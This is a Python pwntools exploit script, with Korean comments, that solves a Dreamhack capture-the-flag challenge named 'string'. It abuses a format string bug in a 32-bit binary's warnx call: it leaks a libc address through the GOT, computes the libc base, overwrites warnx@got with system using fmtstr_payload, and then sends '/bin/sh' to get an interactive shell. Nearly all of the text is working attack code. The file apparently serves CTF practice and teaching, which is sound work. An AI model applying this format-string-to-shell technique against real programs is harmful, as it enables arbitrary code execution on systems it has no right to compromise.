# =====================================================================
# string (Dreamhack) - 포맷 스트링 버그 (FSB) → GOT overwrite
# ---------------------------------------------------------------------
# print() 가 warnx(buf) 로 사용자 입력을 포맷 문자열로 그대로 넘김 → FSB.
#   1) %7$s 로 warnx@got 를 읽어 libc leak → libc base 산출
#   2) fmtstr_payload 로 warnx@got 를 system 주소로 덮어씀 (GOT overwrite)
#   3) 입력 버퍼에 "/bin/sh\x00" 를 넣고 print() 호출 → warnx(=system)("/bin/sh")
# 32비트(i386). 제공 libc 를 LD_PRELOAD 로 로컬 실행에도 동일 적용.
# =====================================================================
from pwn import *

context.arch = 'i386'

e = ELF('./string')
libc = ELF('./libc.so.6')

# 첨부한 libc를 실제 실행에도 사용해야 함
p = process('./string', env={'LD_PRELOAD': './libc.so.6'})

warnx_got = e.got['warnx']

# 1. libc leak
p.sendlineafter(b'> ', b'1')

payload = b'%7$.4sAA'
payload += p32(warnx_got)

p.sendafter(b'Input: ', payload)

p.sendlineafter(b'> ', b'2')
p.recvuntil(b'string: ')

warnx_leak = u32(p.recvn(4))
success(f'warnx: {hex(warnx_leak)}')

# 2. libc base
libc.address = warnx_leak - libc.sym['warnx']

system = libc.sym['system']

success(f'libc_base: {hex(libc.address)}')
success(f'system: {hex(system)}')

# 3. GOT overwrite
p.sendlineafter(b'> ', b'1')

payload = fmtstr_payload(
    5,
    {warnx_got: system},
    write_size='short'
)

assert len(payload) <= 255

p.sendafter(b'Input: ', payload)

# 현재 warnx를 실행하면서 GOT overwrite
p.sendlineafter(b'> ', b'2')

# 4. Trigger
p.sendlineafter(b'> ', b'1')
p.sendafter(b'Input: ', b'/bin/sh\x00')

p.sendlineafter(b'> ', b'2')

p.interactive()
